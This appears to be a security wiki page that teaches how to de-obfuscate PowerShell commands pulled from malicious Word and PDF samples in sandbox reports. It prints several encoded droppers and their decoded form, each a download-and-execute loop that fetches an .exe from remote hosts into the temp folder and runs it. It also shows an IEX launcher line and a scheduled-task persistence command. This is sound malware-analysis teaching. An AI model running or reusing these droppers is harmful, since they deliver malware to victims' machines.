``Welcome to the de-obfuscate-PowerShell wiki!``

``Reference : https://malwaretips.com/threads/how-to-de-obfuscate-powershell-script-commands-examples.76369/ ``

``I am going to present some examples of de-obfuscating PowerShell script commands embedded in malicious documents, using the results from hybrid-analysis.com.``
``.``
``Please, use this method only in a virtual machine, even when you are an experienced user.``
``.``
``Many malicious documents have obfuscated VBA macros that can run encoded and obfuscated script commands (3 code hiding layers). Sometimes the obfuscated VBA functions are visible under the 'Extracted Strings' section in the sample analysis on Free Automated Malware Analysis Service - powered by VxStream Sandbox website, so they can be de-obfuscated and decoded. But often, this could be time-consuming. I noticed, that in many cases, sample analysis shows the code that is run after de-obfuscating macros and decoding PowerShell commands (BASE64 decoding). That code can be seen under the 'Hybrid Analysis' section. But still, in some cases, it is obfuscated and unreadable. In this post, I present the simple method to de-obfuscate one popular code-hiding method.``
``.``
``Let's start with the example from 'Malware Samples 18/10/17 #11'.``
``.``
``0245262.doc``
``Free Automated Malware Analysis Service - powered by VxStream Sandbox - Viewing online file analysis results for '0245262.doc'``
``.``
``Open the above link and navigate to 'Hybrid Analysis' section - you will see something like that:``
``.``
``WINWORD.EXE /n "C:\378cad5cd01226de423b71f4081c18d2a0479b648a829d0e355f55d0863f2c79.doc" (PID: 1096)``
``cmd.exe "cmd /V /C "set %qnWiiHuKf%=p^owe^rs&&set %KdQVMpNqo%=he^ll&&!%qnWiiHuKf%!!%KdQVMpNqo%! -e LgAoACA...AKQAgAA== (PID: 4056)``
``powershell.exe powershell -e LgAoACA...AKQAgAA== (PID: 4092, Additional Context: IEX(-JoIn ('36h119h115U99S114{105U112U116i32:61{32{110c101c119i45S111%98h106m101m99%116m32!45i67S111:109c79c98h106U101S99U116:32c87:83U99%114c105c112%116i46i83i104c101{108%108:59:36!119!101c98m99h108%105%101%110%116m32c61c32h110h101U119%45S111%98!106:101i99{116i32h83%121:115m116h101%109:46!78i101i116U46U87%101S98h67i108{105c101S110h116:59%36{114m97{110U100h111:109h32!61c32i110h101%119:45:111i98%106!101h99m116S32{114%97!110S100U111{109:59{36i117{114S108h115!32:61S32!39S104c116%116c112i58:47m47c102{111S108{120c100{111S103{101%114U109c46U105i110%102c111S47{49%39{46%83i112!108%105U116c40h39S44h39!41!59i36:110i97S109c101h32U61h32%36S114m97!110%100m111U109h46c110%101c120{116m40i49h44U32h54S53U53m51h54m41c59m36U112h97{116{104U32U61%32S36i101i110h118{58%116S101%109%112U32U43!32%39h92S39!32%43i32h36{110!97{109i101S32c43:32i39c46:101S120i101%39h59:102c111U114h101{97%99:104%40m36{117!114h108m32!105i110!32m36c117m114U108%115U41!123c116i114S121U123:36:119i101m98%99S108h105:101:110!116U46!68:111:119h110U108m111:97{100!70i105S108:101U40h36:117!114S108:46U84c111U83m116%114c105{110c103i40U41i44U32!36i112U97m116!104i41!59{83!116%97i114c116%45h80S114m111{99:101U115{115{32h36:112U97:116S104c59U98c114{101!97m107%59!125h99h97m116m99:104!123S119%114i105i116:101m45i104S111%115i116h32c36U95!46S69i120!99{101m112U116{105c111%110:46h77i101U115%115{97:103U101%59!125S125'.sPLIt(':i{mShU!c%') | forEach { ( [iNT] $_ -As [cHAR])})))``
``62602.exe (PID: 3304) 14/63 Hash Seen Before``
``62602.exe g (PID: 3312) 14/63 Hash Seen Before``
``schtasks.exe /CREATE /TN "2SyJgHnV" /TR "%TEMP%\62602.exe" /SC ONLOGON /RL HIGHEST /F (PID: 3332)``
``explorer.exe (PID: 3060) Hash Seen Before``
``(...) Please refer to the XML/JSON reports to view the remaining child processes.``
``DW20.EXE -x -s 1504 (PID: 3024) Hash Seen Before``
``62602.exe (PID: 3276) 14/63``
``.``
``.``
``The string LgAoACA...AKQAgAA== in the above text was shortened, the original string is many times longer and contains encoded (BASE64) malicious PowerShell commands. The IEX is here the dangerous command that runs the code, so it must be skipped!!! You do not want to run the malicious PowerShell script.``
``The last fragment: -JoIn ('36h119h115 ... forEach { ( [iNT] $_ -As [cHAR])})``
``contains obfuscated PowerShell commands and the code that de-obfuscates them.``
``.``
``So, de-obfuscating instructions has the form:``
``-Join ('obfuscated commands here'.sPLIt(':i{mShU!c%') | forEach { ( [iNT] $_ -As [cHAR])})``
``The above instructions tell PowerShell that the numbers (in 'obfuscated commands here') should be converted to appropriate UNICODE characters, and that ':i{mShU!c%' characters are used to split the numbers, so should be skipped when decoding. Next, all decoded characters (space character included) should be joined together.``
``.``
``But, we can use this instruction, too!!!``
``Let's go:``
``.``
``Code:``
``$EncodedString = '36h119h115U99S114{105U112U116i32:61{32{110c101c119i45S111%98h106m101m99%116m32!45i67S111:109c79c98h106U101S99U116:32c87:83U99%114c105c112%116i46i83i104c101{108%108:59:36!119!101c98m99h108%105%101%110%116m32c61c32h110h101U119%45S111%98!106:101i99{116i32h83%121:115m116h101%109:46!78i101i116U46U87%101S98h67i108{105c101S110h116:59%36{114m97{110U100h111:109h32!61c32i110h101%119:45:111i98%106!101h99m116S32{114%97!110S100U111{109:59{36i117{114S108h115!32:61S32!39S104c116%116c112i58:47m47c102{111S108{120c100{111S103{101%114U109c46U105i110%102c111S47{49%39{46%83i112!108%105U116c40h39S44h39!41!59i36:110i97S109c101h32U61h32%36S114m97!110%100m111U109h46c110%101c120{116m40i49h44U32h54S53U53m51h54m41c59m36U112h97{116{104U32U61%32S36i101i110h118{58%116S101%109%112U32U43!32%39h92S39!32%43i32h36{110!97{109i101S32c43:32i39c46:101S120i101%39h59:102c111U114h101{97%99:104%40m36{117!114h108m32!105i110!32m36c117m114U108%115U41!123c116i114S121U123:36:119i101m98%99S108h105:101:110!116U46!68:111:119h110U108m111:97{100!70i105S108:101U40h36:117!114S108:46U84c111U83m116%114c105{110c103i40U41i44U32!36i112U97m116!104i41!59{83!116%97i114c116%45h80S114m111{99:101U115{115{32h36:112U97:116S104c59U98c114{101!97m107%59!125h99h97m116m99:104!123S119%114i105i116:101m45i104S111%115i116h32c36U95!46S69i120!99{101m112U116{105c111%110:46h77i101U115%115{97:103U101%59!125S125'``
``$obfuscatingCharacters = ':i{mShU!c%'``
``-JoIn ($EncodedString.sPLIt($obfuscatingCharacters) | forEach { ( [iNT] $_ -As [cHAR])})``
``.``
``After making copy of the above code and paste to PowerShell console (press also Enter key), you will see de-obfuscated commands:``
``$wscript = new-object -ComObject WScript.Shell;$webclient = new-object System.Net.WebClient;$random = new-object random;``
``$urls = 'http://aaaaa.info/1'.Split(',');$name = $random.next(1, 65536);$path = $env:temp + '\' + $name + '.exe';foreach($url in $urls){try{$webclient.DownloadFile($url.ToString(), $path);Start-Process $path;break;}catch{write-host $_.Exception.Message;}}``
``.``
``.``
``Rech-82559693785.doc``
``Free Automated Malware Analysis Service - powered by VxStream Sandbox - Viewing online file analysis results for 'Rech-82559693785.doc'``
``.``
``Code:``
``$EncodedString = '36,119,115, 99 ,114 ,105 ,112 , 116 ,32 ,61 , 32, 110 , 101 , 119, 45,111,98 , 106 , 101,99,116 ,32 ,45 , 67,111 , 109 , 79,98 ,106 ,101,99, 116, 32,87 , 83,99,114 ,105,112 , 116 ,46, 83, 104 ,101 , 108 ,108,59 , 36 ,119 ,101 ,98,99 ,108,105 ,101, 110 ,116, 32,61, 32 , 110,101, 119 , 45 ,111 , 98, 106, 101 , 99,116 ,32 ,83 , 121 ,115 , 116 , 101, 109 , 46, 78 ,101,116,46 , 87 , 101 , 98 ,67, 108 , 105,101, 110, 116 ,59 , 36 ,114 ,97 , 110,100 ,111, 109, 32 ,61, 32,110 ,101 ,119 ,45, 111, 98,106 ,101,99, 116 , 32, 114 , 97,110,100, 111 ,109, 59 ,36,117 , 114 ,108 ,115 ,32 , 61 , 32,39 ,104 ,116 ,116 , 112 , 58, 47 , 47 , 108, 121 ,109 , 97,110 ,105 ,116 ,101 ,46 , 99 , 111, 109 ,47,82, 119 , 97 , 89,103,97,109,68 , 47,44,104 ,116 ,116 , 112 ,58 , 47, 47,104 ,97 , 108 ,97 , 114 ,105 ,115,46 , 99 ,111, 109 ,47,71 , 72 ,101,47 , 44,104 ,116, 116, 112 ,58 ,47 , 47 , 108, 111 , 118,101 ,110 , 100 ,117 , 115 ,107, 105 , 46 ,99, 111 ,109,47 , 119,69,115, 106,104,78 ,100 , 47,44 , 104 , 116, 116,112 ,58,47,47 ,97,112, 101, 114 ,102,101 , 99 ,116,105 , 109, 97 , 103 , 101 , 46,112 ,108, 47, 47 ,72 , 87 ,109 , 119 ,47, 44, 104, 116 , 116,112 , 58, 47, 47 , 108 ,117, 120, 109, 101 ,100 , 105 , 97 , 46, 99 ,111, 109,46 , 112, 108, 47 ,112 , 111 ,114 ,116,102, 111, 108, 105 ,111,47, 111 , 103,90, 47 , 39, 46, 83,112,108,105,116,40, 39,44, 39, 41, 59, 36, 110, 97, 109 , 101 ,32 ,61,32, 36, 114,97 ,110 , 100 , 111,109,46, 110,101 ,120 , 116 ,40 , 49,44, 32 ,54, 53 ,53 , 51 ,54, 41,59, 36,112,97 ,116, 104 , 32, 61 ,32 , 36,101, 110, 118 , 58,116,101 , 109 ,112 ,32,43 ,32, 39 ,92 , 39,32, 43 ,32 , 36 , 110 ,97, 109 ,101,32 ,43 ,32,39 ,46 , 101,120 , 101,39, 59 , 102,111,114,101, 97,99 ,104,40,36, 117 ,114, 108, 32, 105,110,32, 36 ,117, 114 , 108 , 115 , 41 , 123,116, 114, 121,123 , 36 ,119 , 101 ,98,99 ,108, 105 , 101 , 110 , 116 ,46, 68, 111, 119 ,110,108 ,111,97 ,100,70,105 , 108 ,101 , 40 ,36, 117, 114 , 108 , 46, 84 ,111 , 83 , 116, 114, 105,110, 103,40, 41,44,32 ,36 ,112 , 97 , 116,104 , 41,59 ,83,116,97,114,116,45 , 80 , 114 , 111 , 99 , 101, 115 ,115 ,32 ,36 , 112,97, 116,104,59 ,98 , 114,101, 97, 107 , 59, 125, 99,97 , 116 , 99, 104, 123 , 119, 114 , 105 ,116 , 101,45 , 104 , 111 ,115, 116, 32 , 36 ,95,46 , 69 ,120, 99 , 101,112 ,116,105 ,111 ,110,46, 77, 101 , 115 , 115 , 97 ,103,101, 59, 125, 125'``
``$obfuscatingCharacters = ','``
``-JoIn ($EncodedString.sPLIt($obfuscatingCharacters) | forEach { ( [iNT] $_ -As [cHAR])})``
``.``
``De-obfuscated PowerShell commands:``
``$wscript = new-object -ComObject WScript.Shell;$webclient = new-object System.Net.WebClient;$random = new-object random;``
``$urls = 'http://bbbbb.com/RwaYgamD/,http://ccccc.com/GHe/,http://ddddd.com/wEsjhNd/,http://eeeee.pl//HWmw/,http://fffff.com.pl/portfolio/ogZ/'.Split(',');$name = $random.next(1, 65536);$path = $env:temp + '\' + $name +'.exe';foreach($url in $urls){try{$webclient.DownloadFile($url.ToString(), $path);Start-Process $path;break;}catch{write-host $_.Exception.Message;}}``
``.``
``.``
``index.html.17.doc``
``Free Automated Malware Analysis Service - powered by VxStream Sandbox - Viewing online file analysis results for 'index.html.17'``
``.``
``Code:``
``$EncodedString = '36d119&115;99&114K105&112K116d32;61d32&110}101K119!45K111z98!106n101;99G116&32d45&67G111z109Q79G98!106}101;99!116n32G87!83&99n114Q105K112&116;46;83G104K101Q108z108n59z36Q119d101&98G99&108z105!101;110K116;32n61}32}110d101d119}45d111K98!106z101z99d116G32&83K121K115;116!101n109Q46&78G101;116!46n87&101;98z67Q108}105d101&110&116;59;36&114K97G110n100n111n109&32z61n32}110d101K119!45z111;98!106;101G99Q116d32G114;97&110z100Q111z109G59Q36K117Q114d108}115K32n61;32K39n104}116;116;112z58!47K47;112!105;110}103d115K116K97d116}101d46G99!111}109&47d66z47Q44G104G116G116Q112Q58Q47z47K99!108Q97z110G99n111}109&115Q46}99n111z109Q47G118Q76Q103K75d116G119n109n65d76Q47;44K104&116}116n112}58z47d47d107G101K118G105K110}103n114K101z97G118;101K115G46n99z111d109z47z100&82!47;44}104d116Q116Q112&58z47;47z116z104z105d110;107G45d102&97d99}116z111d114!121}46K99&104!47;111!73;82}106z117}110n119&81&110!47Q44;104!116Q116Q112&58n47&47&109z111z98z105G108&105!122}114d46!99&111z109n47&117;71z102d68Q77}69n47&39}46;83Q112K108n105z116d40!39G44G39;41z59n36!110K97z109Q101G32!61z32!36n114n97&110z100&111}109}46z110n101K120!116d40n49Q44z32&54z53Q53d51;54;41&59}36Q112!97n116&104;32z61!32!36G101n110Q118Q58}116K101;109z112G32z43K32n39Q92!39Q32!43G32z36Q110G97K109n101d32}43n32}39K46&101G120G101d39d59n102d111Q114!101!97d99K104&40n36!117!114z108G32&105d110!32G36d117n114z108n115z41!123&116}114z121;123K36n119z101!98d99;108;105n101n110d116d46d68&111K119Q110Q108!111n97&100d70n105!108z101n40d36!117K114Q108K46!84z111z83n116G114&105&110n103G40K41Q44n32!36G112z97;116z104}41G59z83;116;97n114;116&45G80&114z111!99}101z115G115Q32;36Q112d97Q116}104!59z98Q114&101G97K107K59;125Q99Q97&116d99&104d123z119&114z105;116K101G45!104K111;115;116G32!36K95&46;69K120&99K101&112n116G105;111}110!46!77K101G115K115&97;103!101G59&125!125'``
``$obfuscatingCharacters = '&!Kzd}nQ;G'``
``-JoIn ($EncodedString.sPLIt($obfuscatingCharacters) | forEach { ( [iNT] $_ -As [cHAR])})``
``.``
``De-obfuscated script commands:``
``$wscript = new-object -ComObject WScript.Shell;$webclient = new-object System.Net.WebClient;$random = new-object random;``
``$urls = 'http://ggggg.com/B/,http://hhhhh.com/vLgKtwmAL/,http://iiiii.com/dR/,http://jjjjj.ch/oIRjunwQn/,http://kkkkk.com/uGfDME/'.Split(',');$name = $random.next(1, 65536);$path = $env:temp + '\' + $name + '.exe';foreach($url in $urls){try{$webclient.DownloadFile($url.ToString(), $path);Start-Process $path;break;}catch{write-host $_.Exception.Message;}}``
``.``
``.``
``DHL number 53611761989PDW_YPZLF (29 Sep 17).pdf``
``Free Automated Malware Analysis Service - powered by VxStream Sandbox - Viewing online file analysis results for 'DHL number 53611761989PDW_YPZLF (29 Sep 17).pdf'``
``.``
``Code:``
``$EncodedString = '36 ,119 , 115,99 ,114 ,105, 112 , 116, 32, 61 , 32,110 , 101 , 119,45 ,111 , 98, 106 ,101, 99 , 116,32,45 ,67 ,111, 109 ,79 ,98 , 106, 101, 99,116,32,87,83 , 99,114 , 105 , 112,116,46,83,104 ,101, 108 ,108 ,59, 36, 119,101,98,99 , 108,105,101 , 110 ,116 , 32, 61,32 , 110 ,101, 119,45,111, 98,106 ,101,99,116, 32,83 ,121, 115 , 116 , 101 ,109 ,46 ,78, 101 ,116,46 , 87,101,98, 67,108 , 105,101 ,110 ,116 ,59,36,114,97, 110 ,100 , 111,109,32 ,61, 32 , 110, 101 , 119,45 ,111,98 , 106, 101, 99,116 , 32, 114 ,97 , 110 ,100,111 ,109,59 , 36 ,117, 114, 108,115 , 32, 61 ,32 ,39, 104 ,116,116,112 ,58,47 , 47 ,112,117 ,109,112, 97,46,99 , 111,109, 46,97 , 117 ,47 , 113 , 103 ,73 , 47 ,44,104,116,116, 112 , 58 ,47 , 47,110, 111,118 ,97 , 112 ,108,97,122, 97,46,99 ,111, 109, 47, 109, 47 ,44,104 ,116, 116,112,58 , 47 , 47 ,119 , 105, 99 ,107 , 101, 100,115 , 107 ,105 ,110 , 122 ,46 ,110 , 101,116 ,47 , 73 ,106, 121 ,103 , 104 ,47, 44 , 104 ,116, 116,112 ,58 ,47 , 47 ,114 ,97,105 , 110, 98, 111 , 119, 116, 117 , 114 ,116, 108, 101 ,46 , 111 ,114, 103 , 46,117,107,47 , 79 , 99, 110,100 , 81, 66, 85 ,47, 44 , 104,116 ,116, 112 , 58 , 47, 47,114 ,97, 119 ,109,97,116, 101, 114 ,105 , 97, 108,115,117 ,112 , 112 ,108 , 105,101 ,114 , 115 , 46 , 99, 111,109, 47,77,66 , 78, 111 ,47, 39 ,46,83 , 112 , 108,105 ,116 ,40 , 39,44 ,39,41 ,59 , 36 ,110 ,97, 109,101 ,32, 61 , 32, 36, 114,97 , 110 , 100 , 111 , 109, 46 ,110,101, 120 ,116,40 , 49 , 44 ,32 , 54,53 , 53,51, 54 , 41, 59,36 ,112 , 97 , 116 ,104 , 32, 61,32, 36 , 101 , 110,118 ,58, 116 ,101 , 109 ,112 , 32,43 , 32 ,39 , 92,39,32,43 ,32, 36 ,110 , 97 ,109, 101 , 32 ,43,32, 39 , 46 , 101 ,120,101 , 39 ,59, 102 , 111 ,114 , 101, 97 ,99, 104 ,40,36 , 117,114 , 108,32,105,110, 32, 36 , 117 ,114,108 ,115, 41 , 123,116 ,114 , 121, 123, 36 ,119 , 101 , 98 ,99 ,108 , 105 , 101,110 , 116, 46 ,68 ,111 ,119 , 110, 108, 111,97 , 100,70,105, 108 ,101,40,36, 117,114, 108 , 46,84 , 111, 83,116, 114 , 105, 110 , 103 ,40,41 ,44,32 ,36, 112 ,97 , 116,104, 41 , 59,83,116 , 97 , 114,116 , 45,80 , 114 , 111,99, 101 ,115,115 ,32, 36 , 112 ,97,116, 104, 59 , 98, 114 , 101 ,97,107 , 59 , 125, 99 ,97 ,116,99, 104 ,123,119 , 114 , 105, 116, 101 , 45, 104, 111, 115 ,116 , 32, 36,95 , 46 ,69 , 120,99, 101 , 112 , 116, 105,111 ,110,46 ,77 , 101 , 115 ,115, 97, 103,101, 59 ,125, 125'``
``$obfuscatingCharacters = ','``
``-JoIn ($EncodedString.sPLIt($obfuscatingCharacters) | forEach { ( [iNT] $_ -As [cHAR])})``
``.``
``De-obfuscated PowerShell commands:``
``$wscript = new-object -ComObject WScript.Shell;$webclient = new-object System.Net.WebClient;$random = new-object random;``
``$urls = 'http://lllll.com.au/qgI/,http://mmmmm.com/m/,http://nnnnn.net/Ijygh/,http://ooooo.org.uk/OcndQBU/,``
``http://ppppp.com/MBNo/'.Split(',');$name = $random.next(1, 65536);$path = $env:temp + '\' + $name +'.exe';foreach($url in $urls){try{$webclient.DownloadFile($url.ToString(), $path);Start-Process $path;break;}catch{write-host $_.Exception.Message;}}``
``.``
``.``
``Rechnung.doc``
``Free Automated Malware Analysis Service - powered by VxStream Sandbox - Viewing online file analysis results for '2017-11-Oct-17'``
``.``
``Code:``
``$EncodedString = '36Q119w115F99F114F105}112M116M32Q61u32p110p101M119p45u111u98u106}101S99Z116Z32F45Q67p111Q109F79u98M106Q101S99Z116Z32w87}83G99Q114w105F112}116p46Q83}104}101w108S108G59}36}119F101w98}99G108Z105F101}110F116S32F61F32p110M101F119M45S111u98u106p101w99S116p32}83u121M115w116Z101w109G46M78Z101u116M46u87Z101Q98M67F108Q105S101F110G116F59F36p114Q97S110u100Z111Q109Z32w61w32S110S101G119w45w111}98}106G101Z99}116M32u114w97M110G100G111w109u59M36w117Z114Z108p115S32u61w32F39}104M116p116S112G58S47}47S97}109M105}114S97S98w101G100G105w110}46w99G111M109}47}73}114S113u79Z98G98F87w87Q69Z68Q47Z44Q104p116Q116M112G58u47}47Z97F108p108Q115Z116p97p116Z101Q116u101w110Q116F46S99F111F109M47u84F90p90S87F109Q74Z47F44Z104S116M116M112M58M47u47Q102p105S108F108G105F115u99u104w46S99Z111Z109}47p78Z122}87p77M104F113Q67p115p47w44Z104Q116M116}112Q58Z47w47}101G100p105p116Z105M111Q110w115Q116G114p97}106M101M116G46}99w111S109M47G78}87u99}117S105Z71}71}90F80S47F44M104w116S116S112M58S47M47u101p115p109Z101}105F106Z101Q114G46F101Z117p47}108M112p118S84S119Q118Z100}100p47u39Q46w83}112Z108}105M116S40p39w44F39M41M59Q36S110}97Z109p101M32M61M32Q36p114Q97}110Q100p111w109u46p110Z101F120w116w40M49w44Q32G54G53F53M51w54F41}59Z36G112w97Z116M104u32F61S32}36}101G110Z118u58u116p101}109p112p32u43Z32w39F92Q39}32F43S32u36u110}97p109}101F32M43F32w39G46F101p120Z101Q39w59S102Q111Q114S101F97}99F104G40Z36Q117F114p108S32F105Q110p32p36}117p114u108M115Z41}123Q116G114p121}123M36S119p101S98Q99M108F105S101u110M116G46Q68Z111Q119F110G108w111F97u100Z70w105G108M101Q40u36w117u114F108}46F84u111u83}116Z114}105F110F103S40S41Q44F32u36G112S97M116S104w41Z59Q83}116F97F114S116G45u80Q114S111Q99S101}115Q115F32}36Z112p97Q116u104}59G98p114Z101Z97S107}59u125M99}97M116F99}104u123Z119Q114Q105u116F101w45u104Z111Z115w116M32}36p95Q46w69Z120Q99}101Q112S116u105Q111Q110w46S77S101G115G115Q97S103F101F59Q125u125'``
``$obfuscatingCharacters = 'upM}FwZSQG'``
``-JoIn ($EncodedString.sPLIt($obfuscatingCharacters) | forEach { ( [iNT] $_ -As [cHAR])})``
``.``
``De-obfuscated PowerShell commands:``
``$wscript = new-object -ComObject WScript.Shell;$webclient = new-object System.Net.WebClient;$random = new-object random;``
``$urls = 'http://qqqqq.com/IrqObbWWED/,http://rrrrr.com/TZZWmJ/,http://sssss.com/NzWMhqCs/,http://ttttt.com/NWcuiGGZP/,http://uuuuu.eu/lpvTwvdd/'.Split(',');$name = $random.next(1, 65536);$path = $env:temp + '\' +``
``$name + '.exe';foreach($url in $urls){try{$webclient.DownloadFile($url.ToString(), $path);Start-Process $path;break;}catch{write-host $_.Exception.Message;}}``
``.``
``.``
``REMARKS``
``The PowerShell instructions:``
``-JoIn ($EncodedString.sPLIt($obfuscatingCharacters) | forEach { ( [iNT] $_ -As [cHAR])})``
``do not execute de-obfuscated commands.``
``All malware examples were taken from malware samples tested on Malware Hub (last four weeks).``
``They are very similar. All of them try to use 'new-object System.Net.WebClient' command to download the payloads from the malicious websites. This command is disabled when the ConstrainedLanguage mode is set in PowerShell.``
``.``
``Hope it will help someone.``